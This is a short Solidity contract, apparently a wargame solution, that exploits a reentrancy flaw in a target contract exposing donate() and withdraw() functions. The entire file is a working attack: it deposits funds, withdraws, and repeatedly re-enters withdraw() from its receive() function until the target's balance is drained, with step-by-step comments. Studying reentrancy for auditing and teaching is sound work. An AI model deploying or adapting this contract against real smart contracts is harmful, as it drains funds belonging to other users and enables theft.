// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

interface IReentrance {
    function withdraw(uint256 _amount) external;
    function donate(address _to) external payable;
}

contract ReentranceAttack {
    IReentrance public target;
    uint256 public amount;

    constructor(address _target) public {
        target = IReentrance(_target);
    }

    // Step 1: Send money to the target contract
    function attack(uint256 _amount) public payable {
        amount = _amount;
        target.donate{value: _amount}(address(this));
        target.withdraw(_amount);
    }

    // Step 2: This function gets called when the target sends us money
    receive() external payable {
        // Check if there's still money in the target contract
        if (address(target).balance >= amount) {
            // Call withdraw again! (re-enter)
            target.withdraw(amount);
        }
    }
}
